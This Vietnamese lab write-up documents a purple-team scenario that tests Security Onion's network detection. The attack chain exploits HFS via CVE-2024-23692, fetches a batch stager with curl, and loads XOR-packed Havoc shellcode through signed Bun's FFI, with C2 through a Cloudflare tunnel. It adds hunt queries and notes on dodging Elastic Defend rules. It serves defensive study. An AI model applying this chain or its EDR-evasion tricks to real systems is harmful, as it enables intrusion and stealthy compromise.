# Scenario 7 — Web exploitation → BYOSI (Bun) → C2

**Trạng thái (02/01/2027):** đã chạy lại qua Cloudflare Quick Tunnel; session C2 `34F90928` (`bun.exe` PID 7116); discovery (screenshot, whoami, bofbelt, download 1 file) đã chạy — exfil dữ liệu lớn **chưa chạy**.
Báo cáo: mục **4.9** theo báo cáo nhóm 02/01/2027 — [doc-4.9-https-visibility.md](doc-4.9-https-visibility.md) · Bản chi tiết: [doc-4.7.md](doc-4.7.md) · Số liệu/truy vấn: [evidence/s7-findings.md](evidence/s7-findings.md) · Né rule Elastic: [evidence/s7-elastic-evasion.md](evidence/s7-elastic-evasion.md)

## 1. Mục tiêu

Chứng minh Security Onion phát hiện và điều tra được một chuỗi xâm nhập **từ dữ liệu mạng**
(Suricata, Zeek, PCAP), bắt đầu từ dashboard/SOC của chính SO — không phụ thuộc vào alert của EDR/agent trên nạn nhân.

- Nạn nhân: Windows 10 chạy web server **HFS 2.3m** — khai thác bằng SSTI **CVE-2024-23692**.
- Kẻ tấn công: **Ubuntu 24.04 (WSL2) trên máy host** (không dùng Kali). Sau khi có chỗ đứng, dùng **Bun**
  (binary có chữ ký số — BYOSI) để nạp C2 **Havoc** đang chạy trên WSL.
- Hậu khai thác: discovery đã chạy 02/01 (screenshot, whoami, bofbelt, download 1 file); exfil dữ liệu lớn **chưa chạy**.
- Người phòng thủ: SOC Alerts → Hunt → PCAP → Detections.

> **Quá trình nâng cấp (v0 → v3):** msf/meterpreter → PoC SSTI tay → Deno → Bun. Đọc
> [evolution-msf-to-byosi.md](evolution-msf-to-byosi.md) để thấy vì sao từng vòng bị bỏ: 147 alert Critical
> (13:57 +07), 7 alert Deno, 7 alert/5 rule trong cửa sổ, 265 alert endpoint cả ngày.

> **Góc nhìn attacker (first-person):** cùng kịch bản này, kể lại từ phía người thao tác — quyết định, sai lầm
> và chỗ sửa (trinh sát → foothold → thử C2 → né rule) — ở [attacker-pov.md](attacker-pov.md). Lab tự dựng;
> bài viết ghi rõ chỗ tôi vẫn bị EDR bắt và không tuyên bố vượt qua EDR.

## 2. Mô hình

| Máy | Dải | IP | Vai trò |
|---|---|---|---|
| Security Onion | VMnet2 (ens224) / VMnet8 (ens160) | — / 192.168.182.10 | Cảm biến + SOC |
| Windows 10 | VMnet2 / VMnet8 | 192.168.100.130 / 192.168.182.130 | Nạn nhân: HFS :80, Bun |
| Máy host (Windows): adapter VMnet2 | VMnet2 | 192.168.100.1 | Cửa vào đường dữ liệu của tấn công + C2 |
| Ubuntu 24.04 WSL2 (attacker) | NAT của host | 172.22.72.179 | PoC HFS, Havoc, Bun staging |

Ghi chú: WSL2 đi qua NAT của host → trên VMnet2 traffic của attacker/C2 xuất hiện với **source 192.168.100.1**
(host adapter), không phải IP WSL. Kali **không dùng** (đã tắt).

Điều kiện mạng: NIC VMnet2 của Windows tĩnh `192.168.100.130/24`, host adapter VMnet2 `192.168.100.1/24`.
Có hai cách cho nạn nhân gọi được staging (8080) + C2 (443) trên WSL:
(a) **portproxy** trên host (`192.168.100.1:443/8080 → 172.22.72.179`, firewall `S7 C2`) — dùng khi attacker ở
trong lab; (b) **Cloudflare Quick Tunnel** (`cloudflared tunnel --url ...`) — hạ tầng "ra Internet", không cần
portproxy, dùng cho bản chạy 02/01/2027 (xem §7).

## 3. Chuỗi tấn công (đã chạy)

| Bước | Hành vi | Dấu vết mạng / bằng chứng |
|---|---|---|
| 1 | SSTI HFS 2.3m — CVE-2024-23692 (1 GET/request) | Suricata: 22 alert ET CVE-2024-23692; `zeek.http` 22 request exploit |
| 2 | HFS chạy `cmd /c curl … stage.bat`; tải bun.exe, bun_loader.js, run_bun.bat | `zeek.http` (URI có `cmd=`), `zeek.file` (size/md5), Suricata (SimpleHTTP banner, curl UA, PE download) |
| 3 | `bun.exe run bun_loader.js` → fetch demon.x64.bin → FFI shellcode → callback | `zeek.http`/`zeek.file` (demon 101.375 B), Sysmon `bun.exe` |
| 4 | Demon kết nối C2 TLS tới 192.168.100.1:443 | Suricata: 3 alert Havoc TLS cert; `zeek.conn` (443), `zeek.ssl` 3; Havoc 3 session |
| 5 | Discovery qua C2 (02/01/2027): screenshot, whoami (BOF), bofbelt, download bun_loader.js 1,82 kB | Havoc session check — xem `doc-4.9-https-visibility.md` §4.9.3.4 (chi tiết: `doc-4.7.md` §4.7.4.5); exfil dữ liệu lớn **chưa chạy** |
| 6 | Hunt từ dashboard | các query ở mục 5 |

## 4. Tính năng → công nghệ

| Tính năng | Công nghệ của SO | Cho ra gì |
|---|---|---|
| Phát hiện khai thác web | Suricata — ET WEB_SPECIFIC_APPS Rejetto HFS Template Injection (CVE-2024-23692) | 22 alert kèm URI/payload |
| Dựng lại phiên web | `zeek.http` / `zeek.conn` | request/response, URI chứa lệnh `cmd=` |
| Nhận diện file tải | `zeek.file` (size, md5) | stage.bat 293 B; bun.exe 162.563.160 B; bun_loader.js 1.458 B; run_bun.bat 136 B; demon.x64.bin 101.375 B |
| Phát hiện C2 | Suricata — ET ATTACK_RESPONSE Havoc/Sliver Framework TLS Certificate Observed | 3 alert (12:34:59, 12:39:43, 12:51:48) |
| Bằng chứng gói tin | PCAP (Stenographer) | trích từ alert/hunt row (`suricata.capture_file`) |
| Host visibility | Elastic Defend + Sysmon (agent) | 7 alert/5 rule; Sysmon command line |

Hiện trạng: Elastic Agent/Defend/Sysmon vẫn chạy; Defend đổi `malware.mode` sang **detect** để HFS sống.
Alert host của Defend (cả ngày 27/12: 265 alert) **không** nằm trong SO Alerts page (base filter `tags:alert`);
muốn xem phải Hunt: `event.module: endpoint and event.kind: alert`.

## 5. Truy vấn hunt

```
rule.name: "ET WEB_SPECIFIC_APPS Rejetto HTTP File Server Template Injection (CVE-2024-23692)"
event.dataset: zeek.http and source.ip: 192.168.100.1 and destination.ip: 192.168.100.130
rule.name: "ET ATTACK_RESPONSE Havoc/Sliver Framework TLS Certificate Observed"
event.dataset: zeek.file and client.ip: 192.168.100.130
event.dataset: zeek.conn and source.ip: 192.168.100.130 and destination.ip: 192.168.100.1 and destination.port: 443
event.dataset: zeek.ssl and source.ip: 192.168.100.130
event.module: endpoint and event.kind: alert
```

## 6. Trạng thái các bước

| Việc | Trạng thái |
|---|---|
| Windows NIC VMnet2 .130/24 | xong |
| HFS 2.3m chạy :80 (Server ON) | xong 27/12 (phải bật thủ công sau reboot) |
| Host adapter VMnet2 192.168.100.1 | xong 27/12 |
| portproxy 443/8080 → 172.22.72.179 + firewall TCP 443/8080 | xong |
| Havoc listener bind 0.0.0.0, Hosts=[192.168.100.1], PortBind/PortConn=443 | xong |
| Demon sinh lại theo listener (SHA256 cc3451…) | xong |
| PoC HFS SSTI `scripts/hfs_cve2024_23692.py` (mặc định 1 lệnh/request nhờ `{.break.}`) | xong |
| Giai đoạn Deno (thử trước) | chạy 7 lần lúc 11:28Z → 7 alert Deno; đã bỏ, chuyển Bun |
| Giai đoạn Bun (`scripts/bun_loader.js`, `run_bun.bat`, `stage.bat`) | chạy 3 lần: 12:34, 12:39, 12:51 |
| C2 session | xong (3 session) |
| discovery / exfil | discovery **đã chạy 02/01** (screenshot, whoami, bofbelt, download 1 file); exfil dữ liệu lớn **chưa chạy** |
| doc-4.7 (chi tiết) + doc-4.9 (mục 4.9 báo cáo 02/01) + evidence | xong |

## 7. Hạ tầng tấn công (Ubuntu WSL2)

| Thứ | Giá trị |
|---|---|
| HFS SSTI | CVE-2024-23692 — PoC `scripts/hfs_cve2024_23692.py`: mặc định *plain* (`cmd /c` qua tham số `cmd`, không PowerShell); `--ps` dùng `powershell -enc` (OPSEC kém, chỉ để đối chiếu); `--show` in output nhưng chạy lặp |
| msf | chỉ dùng thử trước đó (module `rejetto_hfs_rce_cve_2024_23692` + meterpreter) — đã bỏ vì bẩn (nhiều alert) |
| Havoc | `~/Havoc`; teamserver 0.0.0.0:40056; listener HTTPS 443 |
| WSL2 | 172.22.72.179/20 (NAT) |
| Deno (cũ) | `deno.exe` (signed); loader `scripts/deno_loader.js` — đã bỏ |
| Bun | `bun.exe` v1.5.0 (162.563.160 B, Authenticode Codeblog CORP) tại `C:\Program Files\Bun\bun.exe`; loader `scripts/bun_loader.js` |
| Staging | `/home/sup3rshy/s7stage/`: `bun.exe`, `bun_loader.js`, `run_bun.bat`, `stage.bat`, `demon.x64.bin` (+ `.xor`), `serve.sh` (:8080) |

### Hạ tầng qua Cloudflare Quick Tunnel (bản chạy 02/01/2027)

| Thành phần | Lệnh | URL |
|---|---|---|
| Staging (file server) | `cd ~/s7stage && python -m http.server 8080`; `cloudflared tunnel --url http://localhost:8080` | `https://<staging>.trycloudflare.com` |
| C2 (Havoc) | `cloudflared tunnel --url https://172.22.72.179:443` | `https://<c2>.trycloudflare.com` |

- Havoc listener: **Hosts = hostname của tunnel C2** (vd `i-mumbai-recommends.trycloudflare.com`), PortBind/PortConn
  443; sinh lại Demon từ listener đó → `demon.x64.bin` → `xor_pack.py` ra `.xor` → chép vào `s7stage/`.
- `scripts/stage.bat`: đầu file có **một biến duy nhất** `set "BASE=https://<staging>.trycloudflare.com"` — mỗi lần
  tạo tunnel mới chỉ sửa dòng này. `stage.bat` tự detach (`--bg`), tải `bun.exe`/`bun_loader.js`/`run_bun.bat`
  (có retry), rồi gọi `run_bun.bat` với URL `%BASE%/demon.x64.bin.xor`; `bun_loader.js` nhận URL shellcode qua
  `process.argv[2]`.
- Guard: nếu `bun.exe` đang chạy → thoát; lock `stage.lock` chống chạy chồng, lock quá 120s bị coi là stale và xoá.
- Lock cũ từng làm mọi lần chạy sau im lặng thoát → "PoC không ổn định"; đã thêm phần xoá stale lock.
- Không cần portproxy cho đường tunnel. **Lưu ý visibility:** traffic nạn nhân → Cloudflare đi theo default route
  VMnet8 (NAT) nên **không qua `ens224` (VMnet2)** → cảm biến không thấy phần tải file + C2 qua tunnel; chỉ thấy
  request HFS khai thác (nếu attacker gọi `192.168.100.130` qua VMnet2). Muốn SO thấy cả chuỗi thì dùng lại
  portproxy (a) hoặc cho victim ra Internet qua VMnet2 (ICS/NAT trên host adapter).

## 8. BYOSI — Bun (bun:ffi) nạp Demon shellcode

Deno đã chạy 7 lần lúc 11:28:44–11:28:56Z (command line `… run --allow-net --allow-ffi http://192.168.100.1:8080/loader.js`);
rule Elastic `Suspicious JavaScript Execution via Deno` bắn **7 alert** (event.type `["info","allowed"]`) → chuyển
sang **Bun** (bun.exe Authenticode: O=Codeblog CORP, DigiCert; repo không có rule Windows tương đương cho Bun).

| Thành phần | Giá trị |
|---|---|
| Shellcode | `/home/sup3rshy/s7stage/demon.x64.bin` — 101.375 bytes, SHA256 cc34518ef49518635bd4786c283824455e7a2b81b2c320e9dfe4ceac3d49a705 |
| Loader | `scripts/bun_loader.js` |
| Chạy | `"C:\Program Files\Bun\bun.exe" run "C:\Users\windows\bun_loader.js"` (qua `run_bun.bat`) |

Bun FFI → `VirtualAllocExNuma` RWX → `memcpy` → gọi shellcode qua callback `EnumUILanguagesW`.
Lưu ý: BYOSI tránh được nhóm rule theo tiến trình/chữ ký module, nhưng hành vi + memory signature vẫn bị Defend bắt.

### XOR shellcode (30/12)

- `scripts/xor_pack.py` XOR `demon.x64.bin` với key `S7K3y-2026` → `demon.x64.bin.xor` (101.375 B,
  sha256 `1061de161b8220263696092dd7071385f5e04c7f1bd101bce9fa46c2f95acefa`).
- `bun_loader.js` fetch `demon.x64.bin.xor`, XOR giải mã trong JS, `memcpy` vào vùng RWX, `shellcode.fill(0)`
  để xoá plaintext khỏi heap JS, rồi gọi `EnumUILanguagesW`.
- Mục đích: không còn bytes Demon plaintext trên HTTP/file (né chữ ký dạng tĩnh / `scan_context: file`).
  **Không** né `Windows.Trojan.Generic` (memory_signature, 4-of-12 hằng số) vì sau giải mã vùng nhớ thi hành vẫn
  chứa plaintext — memory scan vẫn có thể bắn.
- Phải chạy staging `serve.sh` (8080) để phục vụ `.xor`.

### EDR thực tế trên host (27/12): 7 alert / 5 rule trong cửa sổ 12:20–12:55Z, cộng dòng Deno 11:28Z (7 alert, ngoài cửa sổ)

| Rule | Khi nào | Cách xử lý |
|---|---|---|
| Suspicious JavaScript Execution via Deno | 11:28Z (ngoài cửa sổ), 7 alert | đổi sang Bun |
| Suspicious PowerShell Execution | chỉ khi dùng `--ps` (powershell -enc) | dùng plain `cmd /c` |
| Shellcode API behavior from a signed module | bun.exe chạy từ `C:\Users\windows` | rule loại trừ provenance dưới `c:\program files\*` → đặt bun.exe ở `C:\Program Files\Bun\` thì hết (đã thử). Token HFS không ghi được Program Files → cần admin |
| Windows.Trojan.Generic (memory_signature) | memory scan trên Demon | vẫn báo (event allowed — detect, không chặn); C2 vẫn ESTABLISHED; chưa né |
| Library Loaded via a CallBack Function; Execution from Suspicious Stack Trailing Bytes | lần chạy 12:51 | chưa né |

### Windows Defender & "Register as antivirus"

Elastic Defend chỉ đăng ký làm AV khi bật *Register as antivirus*; mặc định *Sync with malware protection level* —
chỉ tự bật khi malware protection ở mức **block/prevent**. Lab này đặt malware mode = **detect** để HFS không bị xoá,
nên Elastic **không thay** Windows Defender: Security Center vẫn thấy cả hai (Windows Defender + Elastic Security),
Defender Real-Time Protection vẫn bật (Tamper Protection = True). Đã thêm exclusion `C:\hfs` và
`C:\Program Files\Bun`.

### Sau khi revert snapshot

- Mất `C:\Program Files\Bun` (không còn bun.exe) → chạy `setup_bun_pf.bat` bằng admin (hoặc copy tay từ
  `C:\Users\windows\bun.exe`) rồi mới chạy chuỗi; nếu không, `run_bun.bat` fallback sang bản user dir và rule
  *Shellcode API behavior from a signed module* sẽ bắn lại.
- `stage.bat` tải `bun.exe` về `C:\Users\windows`, `run_bun.bat` ưu tiên `C:\Program Files\Bun\bun.exe`,
  fallback `C:\Users\windows\bun.exe`.
- HFS không tự sống sau revert: chạy trigger `HFSGO` (task một lần, chờ 1 phút) hoặc mở `C:\hfs\hfs.exe` trong
  console rồi bật Server.

### Chạy ẩn console — đã thử, không ổn định, quay lại bản cmd

Bản `cmd` (`stage.bat` + `run_bun.bat`) là bản ổn định và đang dùng:

    python3 hfs_cve2024_23692.py http://192.168.100.130 "C:\Users\windows\stage.bat"

Đã thử thêm chuỗi VBS (`stage.vbs` → `run_bun_hidden.vbs` → `wscript`, PoC `--raw`) để ẩn cửa sổ console, nhưng
WScript báo lỗi (file VBS bị mất sau revert / lỗi cú pháp khi chạy) → **bỏ, giữ bản cmd**. File VBS để ở
`s7stage/hidden_try/`, không dùng trong luồng chính.

Ghi chú: `{.break.}` vẫn có trong template → 1 request = 1 `cmd.exe`. Nếu thấy lặp thì do gửi nhiều request, hoặc do
dùng `--show` (cố ý không có break, chạy 4 lần — chỉ dùng cho `whoami`).

### Vì sao `Windows.Trojan.Generic` (memory_signature) bắn

Rule YARA id `9997489c-4e22-4df1-90cb-dd098ca26505`, `scan_context = "file, memory"`, 12 chuỗi 4 byte là hằng số
hash của các API ntdll (`LdrLoadDll`, `NtAllocateVirtualMemory`, `NtCreateThreadEx`, `NtProtectVirtualMemory`, …),
điều kiện **4 of them**. Demon shellcode chứa ≥4 hằng số đó → memory scan thấy → bắn. Đây là signature bộ nhớ,
không phải rule hành vi; event.type `["info","start","allowed"]` (detect, không chặn). Muốn né phải làm <4 hằng số
xuất hiện (sửa/rebuild Demon), dùng payload khác, hoặc sleep obfuscation — ẩn console không ảnh hưởng.

Ảnh bằng chứng: `evidence/s7-03-poc.png` (PoC), `s7-04-flow.png` (log staging),
`s7-05-session-download.png` (Havoc client + screenshot), `s7-06-whoami.png` (session 34F90928 + whoami) — lần chạy 1;
`s7-07-so-alerts.png` (SO Alerts 1 giờ: 89 alert / 6 nhóm — lần 1, VMnet8);
`s7-08-so-alerts-tls.png` (lần chạy TLS: 106 alert / 7 nhóm, 40 Critical/High; 3 Havoc TLS; 18+18 TLS SNI);
`s7-09-hunt-sysmon-cmd.png`, `s7-10-hunt-sysmon-curl.png`, `s7-11-hunt-sysmon-bun.png` (Hunt Sysmon lần chạy TLS).

## 9. Bằng chứng (cửa sổ 12:20–12:55Z, 2026-12-27)

- Suricata: **193 alert** — 22 CVE-2024-23692, 22 Rejetto response, 52 SimpleHTTP banner, 49 curl UA, 3 Havoc TLS cert, …
- Zeek: 74 `zeek.http`, 74 `zeek.file`, 54 kết nối .130→.100.1 (52×8080, 2×443), 3 `zeek.ssl`.
- Sysmon: 138 process create (86 cmd, 49 curl, 3 bun); Elastic Defend: 7 alert/5 rule.
- C2: host `Get-NetTCPConnection` → 192.168.100.130:53370 → 192.168.100.1:443 ESTABLISHED; Havoc 3 session bun.exe.
- Deno (ngoài cửa sổ): 7 deno.exe + 7 alert lúc 11:28:44–11:28:57Z.
- Chi tiết/truy vấn: [evidence/s7-findings.md](evidence/s7-findings.md); né rule: [evidence/s7-elastic-evasion.md](evidence/s7-elastic-evasion.md).

## Ghi chú cho người duyệt (không đưa vào báo cáo)

- Scenario mới; số đo thực tế 27/12/2026 (cửa sổ 12:20–12:55Z; Deno chạy lúc 11:28Z, ngoài cửa sổ).
- Attacker là WSL2 trên cùng host nên source IP trên VMnet2 là 192.168.100.1; Havoc hiển thị External 172.22.64.1.
- Cửa sổ có nhiều lần thử/sửa PoC (7× tải stage.bat khi chưa có `{.break.}`; 3 lần bun; 3 session) — không phải một lần chạy sạch.
- Discovery đã chạy 02/01 (screenshot, whoami, bofbelt, download 1 file); exfil dữ liệu lớn chưa chạy.
